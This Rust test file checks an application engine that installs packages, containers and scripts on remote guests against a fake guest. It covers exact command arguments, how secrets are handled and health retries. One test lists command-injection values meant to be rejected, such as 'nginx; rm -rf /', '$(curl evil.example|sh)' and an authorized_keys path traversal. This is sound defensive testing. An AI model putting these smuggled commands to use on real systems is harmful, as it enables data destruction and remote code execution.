//! Application engine tests (design v2, section 4.2; INV-5, INV-9, SEC-05,
//! QA-03). Everything runs against `FakeGuest`: no SSH, no network.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use scwc_application::apps::AppEngine;
use scwc_application::catalog::{Catalog, ManifestFormat};
use scwc_application::error::ErrorKind;
use scwc_application::guest::RUN_WRAPPER;
use scwc_application::ports::*;
use scwc_domain::*;
use scwc_test_support::*;
use std::net::Ipv4Addr;
use std::sync::Arc;
use std::sync::atomic::Ordering;
use tokio_util::sync::CancellationToken;

const TOKEN_REF: &str = API_KEY_REF;
const TOKEN_VALUE: &str = API_KEY_VALUE;

fn target() -> GuestTarget {
    GuestTarget {
        host: Ipv4Addr::new(203, 0, 113, 7),
        port: 22,
        user: "root".into(),
        key_ref: "/home/op/.ssh/id_ed25519".into(),
        host_key: HostKeyPolicy::RecordForDeployment(DeploymentId::generate()),
    }
}

fn engine(h: &Harness) -> AppEngine {
    AppEngine::from_ports(&h.ports)
}

fn none() -> CancellationToken {
    CancellationToken::new()
}

fn def(h: &Harness, body: &str) -> ApplicationDef {
    let text = format!(
        "schema = \"scaleway-client/v1\"\nkind = \"application\"\nname = \"demo\"\nversion = \"1.2.0\"\n{body}"
    );
    let catalog = Catalog::new(h.ports.clone(), h.ports.manifests.clone());
    match catalog.parse(&text, ManifestFormat::Toml, "test").unwrap() {
        Manifest::Application(app) => app,
        other => panic!("not an application: {other:?}"),
    }
}

/// The command the engine asked for, without the fixed run wrapper.
/// `None`: the command did not go through the wrapper.
fn user_argv(command: &GuestCommand) -> Option<Vec<String>> {
    let a = &command.argv;
    (a.len() > 10 && a[0] == "timeout" && a[4] == "bash" && a[6] == RUN_WRAPPER)
        .then(|| a[10..].to_vec())
}

/// Every wrapped command, in order.
fn user_commands(h: &Harness) -> Vec<Vec<String>> {
    h.guest
        .commands
        .lock()
        .unwrap()
        .iter()
        .filter_map(user_argv)
        .collect()
}

fn argv(words: &[&str]) -> Vec<String> {
    words.iter().map(|w| (*w).to_owned()).collect()
}

/// A wrapped command prefix for scripting the fake: the wrapper with this
/// timeout and no environment file, followed by `words`.
fn wrapped(timeout_secs: u64, words: &[&str]) -> Vec<String> {
    let mut prefix = argv(&["timeout", "--signal=TERM", "--kill-after=5"]);
    prefix.push(timeout_secs.to_string());
    prefix.extend(argv(&["bash", "-c", RUN_WRAPPER, "scwc-run", "-", "-"]));
    prefix.extend(argv(words));
    prefix
}

fn on(h: &Harness, prefix: Vec<String>, responses: Vec<Result<GuestOutput, GuestError>>) {
    let prefix: Vec<&str> = prefix.iter().map(String::as_str).collect();
    h.guest.on(&prefix, responses);
}

/// Every wrapped command succeeds unless a longer prefix says otherwise.
fn guest_accepts_everything(h: &Harness) {
    h.guest.on(&["timeout"], vec![guest_ok("")]);
    h.guest.on(&["rm"], vec![guest_ok("")]);
}

const FULL: &str = r#"
[install]
packages = ["nginx", "curl"]
snaps = [{ name = "hello", channel = "latest/stable", classic = true }, { name = "jq" }]
[[install.files]]
content = "listen 8080;\n"
dest = "/etc/app/app.conf"
mode = "0640"
[[install.containers]]
name = "web"
image = "docker.io/library/nginx:1.27"
ports = ["8080:80", "8443:443"]
env = { MODE = "container" }
args = ["nginx", "-g", "daemon off;"]
gpus = true
restart = "unless-stopped"
[[install.steps]]
name = "configure"
run = "set -e\necho configured > /opt/marker"
sudo = true
timeout_secs = 77
[env]
REGION = "fr-par"
[start]
run = "systemctl start app"
timeout_secs = 33
"#;

#[tokio::test]
async fn app_engine_packages_snaps_and_containers_use_exact_argument_vectors() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    // Docker is missing: the engine installs docker.io with apt.
    on(
        &h,
        wrapped(60, &["docker", "--version"]),
        vec![guest_exit(127, "docker: command not found")],
    );
    on(
        &h,
        wrapped(300, &["docker", "rm"]),
        vec![guest_exit(
            1,
            "Error response from daemon: No such container: web",
        )],
    );
    let app = def(&h, FULL);
    let report = engine(&h).install(&app, &target(), &none()).await.unwrap();

    let commands = user_commands(&h);
    let env_file = h.guest.uploaded(".env");
    let container_env = env_file
        .iter()
        .find(|u| u.path.starts_with("/tmp/scwc-container-"))
        .unwrap()
        .path
        .clone();
    let apt = ["env", "DEBIAN_FRONTEND=noninteractive", "apt-get"];
    let expected: Vec<Vec<String>> = vec![
        argv(&[apt[0], apt[1], apt[2], "update"]),
        argv(&[apt[0], apt[1], apt[2], "install", "-y", "nginx", "curl"]),
        argv(&[
            "snap",
            "install",
            "hello",
            "--channel=latest/stable",
            "--classic",
        ]),
        argv(&["snap", "install", "jq"]),
        argv(&["mkdir", "-p", "--", "/etc/app"]),
        argv(&["docker", "--version"]),
        argv(&[apt[0], apt[1], apt[2], "update"]),
        argv(&[apt[0], apt[1], apt[2], "install", "-y", "docker.io"]),
        argv(&["docker", "pull", "docker.io/library/nginx:1.27"]),
        argv(&["docker", "rm", "-f", "web"]),
        argv(&[
            "docker",
            "run",
            "-d",
            "--name",
            "web",
            "--restart",
            "unless-stopped",
            "-p",
            "8080:80",
            "-p",
            "8443:443",
            "--env-file",
            &container_env,
            "--gpus",
            "all",
            "docker.io/library/nginx:1.27",
            "nginx",
            "-g",
            "daemon off;",
        ]),
        argv(&["rm", "-f", "--", &container_env]),
        // The step and start: the operator's script, on standard input.
        argv(&["bash", "-s"]),
        argv(&["bash", "-s"]),
    ];
    assert_eq!(commands, expected);

    // Fixed commands run as root; none of them carries a script.
    let all = h.guest.commands.lock().unwrap().clone();
    for command in all.iter().filter(|c| user_argv(c).is_some()) {
        let user = user_argv(command).unwrap();
        if user != argv(&["bash", "-s"]) {
            assert!(command.sudo, "{user:?} must run as root");
            assert!(command.stdin_secret.is_none(), "{user:?} carries stdin");
        }
    }
    // The file was written with its mode, as root.
    let file = &h.guest.uploaded("/etc/app/app.conf")[0];
    assert_eq!(file.mode, 0o640);
    assert!(file.sudo);
    assert_eq!(file.text(), "listen 8080;\n");
    // The container environment is a 0600 file with both environments.
    let env = h
        .guest
        .uploads
        .lock()
        .unwrap()
        .iter()
        .find(|u| u.path == container_env)
        .cloned()
        .unwrap();
    assert_eq!(env.mode, 0o600);
    assert_eq!(env.text(), "MODE=container\nREGION=fr-par\n");

    let steps: Vec<&str> = report.steps.iter().map(|s| s.step.as_str()).collect();
    assert_eq!(
        steps,
        [
            "packages",
            "snap:hello",
            "snap:jq",
            "file:/etc/app/app.conf",
            "docker",
            "container:web",
            "step:configure",
            "start"
        ]
    );
    assert_eq!(report.application, "demo");
}

#[tokio::test]
async fn app_engine_docker_is_not_installed_when_it_is_present() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let app = def(
        &h,
        "[[install.containers]]\nname = \"web\"\nimage = \"nginx:1.27\"\n",
    );
    engine(&h).install(&app, &target(), &none()).await.unwrap();
    let commands = user_commands(&h);
    assert_eq!(
        commands,
        vec![
            argv(&["docker", "--version"]),
            argv(&["docker", "pull", "nginx:1.27"]),
            argv(&["docker", "rm", "-f", "web"]),
            // No environment, so no environment file and no `--gpus`.
            argv(&[
                "docker",
                "run",
                "-d",
                "--name",
                "web",
                "--restart",
                "unless-stopped",
                "nginx:1.27"
            ]),
        ]
    );
    assert!(h.guest.uploads.lock().unwrap().is_empty());
}

#[tokio::test]
async fn sec_05_hostile_names_are_rejected_before_anything_reaches_the_guest() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let good = def(&h, FULL);
    let mut hostile: Vec<(&str, ApplicationDef)> = Vec::new();

    let mut a = good.clone();
    a.install.packages = vec!["nginx; rm -rf /".into()];
    hostile.push(("package with a shell command", a));
    let mut a = good.clone();
    a.install.packages = vec!["--allow-unauthenticated".into()];
    hostile.push(("package that is an option", a));
    let mut a = good.clone();
    a.install.containers[0].image = "nginx `id`".into();
    hostile.push(("image with backticks", a));
    let mut a = good.clone();
    a.install.containers[0].image = "nginx:1.27 --privileged".into();
    hostile.push(("image with a space", a));
    let mut a = good.clone();
    a.install.containers[0].image = "$(curl evil.example|sh)".into();
    hostile.push(("image with a substitution", a));
    let mut a = good.clone();
    a.install.containers[0].name = "web;reboot".into();
    hostile.push(("container name with a separator", a));
    let mut a = good.clone();
    a.install.containers[0].ports = vec!["80:80 -v /:/host".into()];
    hostile.push(("port mapping with an option", a));
    let mut a = good.clone();
    a.install.containers[0].restart = "always --privileged".into();
    hostile.push(("restart policy with an option", a));
    let mut a = good.clone();
    a.install.snaps[0].name = "hello && id".into();
    hostile.push(("snap name with a command", a));
    let mut a = good.clone();
    a.install.snaps[0].channel = Some("--dangerous".into());
    hostile.push(("snap channel that is an option", a));
    let mut a = good.clone();
    a.install.files[0].dest = "/etc/../root/.ssh/authorized_keys".into();
    hostile.push(("file path with ..", a));
    let mut a = good.clone();
    a.install.files[0].mode = "u+s".into();
    hostile.push(("file mode that is not octal", a));

    for (what, app) in hostile {
        let err = engine(&h)
            .install(&app, &target(), &none())
            .await
            .expect_err(what);
        assert_eq!(err.kind, ErrorKind::Usage, "{what}: {err:?}");
        assert!(
            h.guest.commands.lock().unwrap().is_empty(),
            "{what}: a command reached the guest"
        );
        assert!(
            h.guest.uploads.lock().unwrap().is_empty(),
            "{what}: a file reached the guest"
        );
    }
}

#[tokio::test]
async fn app_engine_refuses_a_definition_with_unembedded_local_files() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let mut app = def(&h, FULL);
    app.install.files[0].content = None;
    app.install.files[0].source = Some("./app.conf".into());
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::Usage);
    assert!(err.message.contains("local files"), "{}", err.message);
    assert!(h.guest.commands.lock().unwrap().is_empty());
}

const WITH_SECRET: &str = r#"
[[install.containers]]
name = "api"
image = "registry.example/api:2"
env = { PORT = "8080" }
[[install.steps]]
name = "login"
run = "echo \"$API_TOKEN\" | app login --stdin"
timeout_secs = 77
[env]
MODE = "production"
[secret_env]
API_TOKEN = "keyring:scaleway-client/nemotron-api-key"
[start]
run = "app start"
"#;

#[tokio::test]
async fn inv_5_secret_values_never_reach_argv_logs_or_results() {
    let h = Harness::new();
    assert_eq!(TOKEN_REF, "keyring:scaleway-client/nemotron-api-key");
    // The guest echoes the secret back: output is untrusted data.
    h.guest.on(
        &["timeout"],
        vec![guest_ok(&format!("logged in with {TOKEN_VALUE}\n"))],
    );
    h.guest.on(&["rm"], vec![guest_ok("")]);
    let app = def(&h, WITH_SECRET);
    let report = engine(&h).install(&app, &target(), &none()).await.unwrap();

    for arg in h.guest.all_arguments() {
        assert!(!arg.contains(TOKEN_VALUE), "secret in argv: {arg}");
        assert!(!arg.contains("production"), "env value in argv: {arg}");
    }
    let json = serde_json::to_string(&report).unwrap();
    assert!(!json.contains(TOKEN_VALUE), "secret in the report: {json}");
    assert!(!h.progress.text().contains(TOKEN_VALUE));

    // The secret exists on the guest only in 0600 environment files, and
    // each of them was removed again.
    let uploads = h.guest.uploads.lock().unwrap().clone();
    let with_secret: Vec<&FakeUpload> = uploads
        .iter()
        .filter(|u| u.text().contains(TOKEN_VALUE))
        .collect();
    assert_eq!(with_secret.len(), 3, "container, step and start");
    for upload in &with_secret {
        assert_eq!(upload.mode, 0o600, "{}", upload.path);
        assert!(upload.path.ends_with(".env"), "{}", upload.path);
        let removed =
            h.guest.argvs().iter().any(|a| {
                a.len() >= 4 && a[a.len() - 4..] == ["rm", "-f", "--", upload.path.as_str()]
            });
        assert!(removed, "{} was not removed", upload.path);
    }
    let container = with_secret
        .iter()
        .find(|u| u.path.starts_with("/tmp/scwc-container-"))
        .unwrap();
    assert_eq!(
        container.text(),
        format!("MODE=production\nPORT=8080\nAPI_TOKEN={TOKEN_VALUE}\n")
    );
    // The definition itself holds the reference, never the value.
    let stored = serde_json::to_string(&app).unwrap();
    assert!(stored.contains(TOKEN_REF));
    assert!(!stored.contains(TOKEN_VALUE));
}

#[tokio::test]
async fn inv_5_a_failing_step_does_not_leak_the_secret_it_printed() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    h.guest.on(
        &["timeout", "--signal=TERM", "--kill-after=5", "77"],
        vec![guest_exit(
            1,
            &format!("login failed for token {TOKEN_VALUE}\n"),
        )],
    );
    let app = def(&h, WITH_SECRET);
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert!(err.message.contains("step:login"), "{}", err.message);
    assert!(!err.message.contains(TOKEN_VALUE), "{}", err.message);
    assert!(!serde_json::to_string(&err).unwrap().contains(TOKEN_VALUE));
    assert!(!h.progress.text().contains(TOKEN_VALUE));
}

#[tokio::test]
async fn app_engine_an_unresolvable_secret_stops_before_the_guest() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let app = def(
        &h,
        "[secret_env]\nAPI_TOKEN = \"file:missing_token\"\n[start]\nrun = \"app start\"\n",
    );
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::Usage);
    assert!(
        err.message.contains("secret_env.API_TOKEN"),
        "{}",
        err.message
    );
    assert!(h.guest.commands.lock().unwrap().is_empty());
}

const WITH_RECIPE: &str = r#"
[install]
recipe = { name = "fake-recipe", version = "1", params = { flavour = "small" } }
packages = ["nginx"]
snaps = [{ name = "hello" }]
[[install.files]]
content = "x"
dest = "/etc/app.conf"
[[install.containers]]
name = "web"
image = "nginx:1.27"
[[install.steps]]
name = "configure"
run = "true"
timeout_secs = 77
[secret_env]
license = "keyring:scaleway-client/license"
[start]
run = "app start"
timeout_secs = 33
"#;

fn with_recipe(capture_supported: bool) -> (Harness, Arc<ScriptedInstaller>) {
    let recipe = Arc::new(ScriptedInstaller::new(capture_supported));
    let h = Harness::with_installers(Arc::new(StaticInstallers::default().with(recipe.clone())));
    guest_accepts_everything(&h);
    (h, recipe)
}

#[tokio::test]
async fn app_engine_installs_in_the_contract_order_and_delegates_to_the_recipe() {
    let (h, recipe) = with_recipe(true);
    let app = def(&h, WITH_RECIPE);
    let report = engine(&h).install(&app, &target(), &none()).await.unwrap();

    // The recipe ran first, through the installer registry, with the
    // secret its descriptor names.
    assert_eq!(
        recipe.steps(),
        [
            "preflight",
            "install",
            "configure",
            "validate",
            "discover_endpoints"
        ]
    );
    assert_eq!(*recipe.secrets_seen.lock().unwrap(), ["license"]);

    // Then: packages, snaps, files, containers, steps, start.
    let steps: Vec<&str> = report.steps.iter().map(|s| s.step.as_str()).collect();
    assert_eq!(
        steps,
        [
            "preflight",
            "install",
            "configure",
            "packages",
            "snap:hello",
            "file:/etc/app.conf",
            "container:web",
            "step:configure",
            "start"
        ]
    );
    let events = h.guest.events.lock().unwrap().clone();
    let position = |needle: &str| {
        events
            .iter()
            .position(|e| e.contains(needle))
            .unwrap_or_else(|| panic!("{needle} did not happen: {events:#?}"))
    };
    let order = [
        position("apt-get install -y nginx"),
        position("snap install hello"),
        position("upload /etc/app.conf"),
        position("docker pull nginx:1.27"),
        position(" 77 bash -c"),
        position(" 33 bash -c"),
    ];
    assert!(order.windows(2).all(|w| w[0] < w[1]), "{order:?}");
}

#[tokio::test]
async fn app_engine_a_failing_step_fails_the_install_with_its_name_and_a_bounded_message() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let noisy = format!(
        "\n\u{1b}[31mfatal\u{1b}[0m: disk is full {}\nsecond line\n",
        "x".repeat(5000)
    );
    h.guest.on(
        &["timeout", "--signal=TERM", "--kill-after=5", "77"],
        vec![guest_exit(3, &noisy)],
    );
    let app = def(&h, FULL);
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::Failure);
    assert!(
        err.message
            .starts_with("application demo: step step:configure failed: exit code 3: "),
        "{}",
        err.message
    );
    assert!(err.message.contains("disk is full"));
    assert!(!err.message.contains('\u{1b}'), "control characters kept");
    assert!(!err.message.contains("second line"));
    assert!(err.message.len() < 500, "{} bytes", err.message.len());
    // Nothing after the failed step ran: no start (timeout 33).
    assert_eq!(
        h.guest
            .ran(&["timeout", "--signal=TERM", "--kill-after=5", "33"]),
        0
    );
}

#[tokio::test]
async fn app_engine_a_failing_package_install_stops_before_the_next_stage() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    on(
        &h,
        wrapped(
            1800,
            &[
                "env",
                "DEBIAN_FRONTEND=noninteractive",
                "apt-get",
                "install",
            ],
        ),
        vec![guest_exit(100, "E: Unable to locate package nginx")],
    );
    let app = def(&h, FULL);
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert!(
        err.message
            .contains("step packages failed: exit code 100: E: Unable to locate package nginx"),
        "{}",
        err.message
    );
    assert!(!user_commands(&h).iter().any(|c| c[0] == "snap"));
}

#[tokio::test]
async fn inv_9_a_gated_or_unhealthy_recipe_never_yields_an_installed_application() {
    let (h, recipe) = with_recipe(true);
    let app = def(&h, WITH_RECIPE);
    recipe.fail_step("install", true);
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::CapabilityUnsupported);
    assert!(err.message.contains("gated"), "{}", err.message);
    assert!(
        user_commands(&h).is_empty(),
        "packages ran after a gated step"
    );

    *recipe.fail.lock().unwrap() = None;
    *recipe.unhealthy.lock().unwrap() = true;
    let err = engine(&h)
        .install(&app, &target(), &none())
        .await
        .unwrap_err();
    assert!(err.message.contains("recipe:validate"), "{}", err.message);
    assert!(user_commands(&h).is_empty());

    // A recipe that is not installed is refused before the guest.
    let mut unknown = app.clone();
    unknown.install.recipe.as_mut().unwrap().name = "nope".into();
    let err = engine(&h)
        .install(&unknown, &target(), &none())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::CapabilityUnsupported);
}

#[tokio::test]
async fn app_engine_a_cancelled_install_stops_between_steps() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let cancel = CancellationToken::new();
    cancel.cancel();
    let err = engine(&h)
        .install(&def(&h, FULL), &target(), &cancel)
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::Interrupted);
    assert!(h.guest.commands.lock().unwrap().is_empty());
}

const WITH_HEALTH: &str = r#"
[env]
GREETING_FILE = "/opt/hello/greeting"
[[health]]
name = "http"
kind = "http"
port = 8080
path = "/healthz"
expect_status = 200
retries = 5
interval_secs = 7
[[health]]
name = "greeting"
kind = "command"
run = "test -s \"$GREETING_FILE\""
retries = 2
interval_secs = 3
[[endpoints]]
name = "api"
scheme = "http"
port = 8080
base_path = "/v1"
protocol = "openai"
[idle]
probe = "test \"$(cat /proc/loadavg | cut -d. -f1)\" -lt 1"
"#;

#[tokio::test]
async fn app_engine_health_retries_with_the_definitions_retries_and_interval() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    h.guest.on(
        &["curl"],
        vec![guest_ok("000"), guest_ok("503"), guest_ok("200")],
    );
    let app = def(&h, WITH_HEALTH);
    let before = h.clock.slept_secs.load(Ordering::SeqCst);
    let report = engine(&h).health(&app, &target()).await.unwrap();
    assert!(report.is_healthy(), "{report:?}");
    assert_eq!(h.guest.ran(&["curl"]), 3);
    // Two failed attempts, each followed by the definition's interval.
    assert_eq!(h.clock.slept_secs.load(Ordering::SeqCst) - before, 14);
    assert_eq!(report.checks[0].name, "http");
    assert_eq!(report.checks[0].detail, "HTTP 200 (attempt 3)");
    assert_eq!(report.checks[1].name, "greeting");
    // The command check sees the application's environment, in a file.
    let env = h.guest.uploaded(".env");
    assert_eq!(env.len(), 1);
    assert_eq!(env[0].text(), "GREETING_FILE=/opt/hello/greeting\n");
}

#[tokio::test]
async fn app_engine_health_gives_up_after_the_retries_and_reports_the_check() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    h.guest.on(&["curl"], vec![guest_ok("503")]);
    let app = def(&h, WITH_HEALTH);
    let before = h.clock.slept_secs.load(Ordering::SeqCst);
    let report = engine(&h).health(&app, &target()).await.unwrap();
    assert!(!report.is_healthy());
    // One try plus five retries, with five sleeps in between.
    assert_eq!(h.guest.ran(&["curl"]), 6);
    assert_eq!(h.clock.slept_secs.load(Ordering::SeqCst) - before, 35);
    assert!(!report.checks[0].ok);
    assert!(
        report.checks[0]
            .detail
            .starts_with("HTTP 503, expected 200"),
        "{}",
        report.checks[0].detail
    );
    // The other check still ran, and passed.
    assert!(report.checks[1].ok);

    // An application without checks says so, and counts as healthy.
    let none = def(&h, "");
    let report = engine(&h).health(&none, &target()).await.unwrap();
    assert!(report.is_healthy());
    assert!(report.checks[0].detail.contains("no health check"));
}

#[tokio::test]
async fn app_engine_idle_probe_endpoints_start_and_stop() {
    let h = Harness::new();
    guest_accepts_everything(&h);
    let e = engine(&h);
    let app = def(&h, WITH_HEALTH);

    // Exit 0: idle. Any other exit: not idle. No probe: no answer.
    assert_eq!(e.is_idle(&app, &target()).await.unwrap(), Some(true));
    h.guest.on(&["timeout"], vec![guest_exit(1, "")]);
    assert_eq!(e.is_idle(&app, &target()).await.unwrap(), Some(false));
    let plain = def(&h, "");
    assert_eq!(e.is_idle(&plain, &target()).await.unwrap(), None);
    // A guest that cannot be reached says nothing about idleness.
    h.guest.on(
        &["timeout"],
        vec![Err(GuestError {
            class: FailureClass::Network,
            message: "connection refused".into(),
        })],
    );
    assert!(e.is_idle(&app, &target()).await.is_err());

    let ip = Ipv4Addr::new(203, 0, 113, 9);
    let discovered = [
        EndpointDef {
            name: "api".into(),
            scheme: Scheme::Https,
            port: 1,
            base_path: "/ignored".into(),
        },
        EndpointDef {
            name: "admin".into(),
            scheme: Scheme::Https,
            port: 9443,
            base_path: "/".into(),
        },
    ];
    let endpoints = e.endpoints(&app, ip, &discovered);
    assert_eq!(endpoints.len(), 2);
    assert_eq!(endpoints[0].name, "api");
    assert_eq!(endpoints[0].url, "http://203.0.113.9:8080/v1");
    assert_eq!(endpoints[0].protocol, EndpointProtocol::Openai);
    assert_eq!(endpoints[1].url, "https://203.0.113.9:9443");

    // Start and stop exist only when the definition has them.
    guest_accepts_everything(&h);
    assert!(!e.start(&plain, &target()).await.unwrap());
    assert!(!e.stop(&plain, &target()).await.unwrap());
    let full = def(&h, FULL);
    assert!(e.start(&full, &target()).await.unwrap());
    h.guest
        .on(&["timeout"], vec![guest_exit(5, "unit not found")]);
    let err = e.start(&full, &target()).await.unwrap_err();
    assert!(
        err.message
            .contains("step start failed: exit code 5: unit not found"),
        "{}",
        err.message
    );
}

#[tokio::test]
async fn app_engine_prepare_capture_runs_the_recipe_then_the_definitions_script() {
    let (h, recipe) = with_recipe(true);
    let mut app = def(&h, WITH_RECIPE);
    app.capture = Some(CaptureSpec {
        supported: true,
        prepare: Some("sync".into()),
    });
    let steps = engine(&h).prepare_capture(&app, &target()).await.unwrap();
    assert_eq!(recipe.steps(), ["prepare_capture"]);
    let names: Vec<&str> = steps.iter().map(|s| s.step.as_str()).collect();
    assert_eq!(names, ["prepare_capture", "capture.prepare"]);
    assert_eq!(user_commands(&h), vec![argv(&["bash", "-s"])]);

    // A recipe that came back from a snapshot is finalized.
    let step = engine(&h).restore_finalize(&app, &target()).await.unwrap();
    assert_eq!(step.unwrap().step, "restore_finalize");

    // `supported = false` and a recipe without capture are refused before
    // anything runs on the guest.
    h.guest.commands.lock().unwrap().clear();
    app.capture = Some(CaptureSpec {
        supported: false,
        prepare: None,
    });
    let err = engine(&h)
        .prepare_capture(&app, &target())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::CapabilityUnsupported);
    let (h2, _) = with_recipe(false);
    let app2 = def(&h2, WITH_RECIPE);
    let err = engine(&h2)
        .prepare_capture(&app2, &target())
        .await
        .unwrap_err();
    assert_eq!(err.kind, ErrorKind::CapabilityUnsupported);
    assert!(h.guest.commands.lock().unwrap().is_empty());
    assert!(h2.guest.commands.lock().unwrap().is_empty());
}
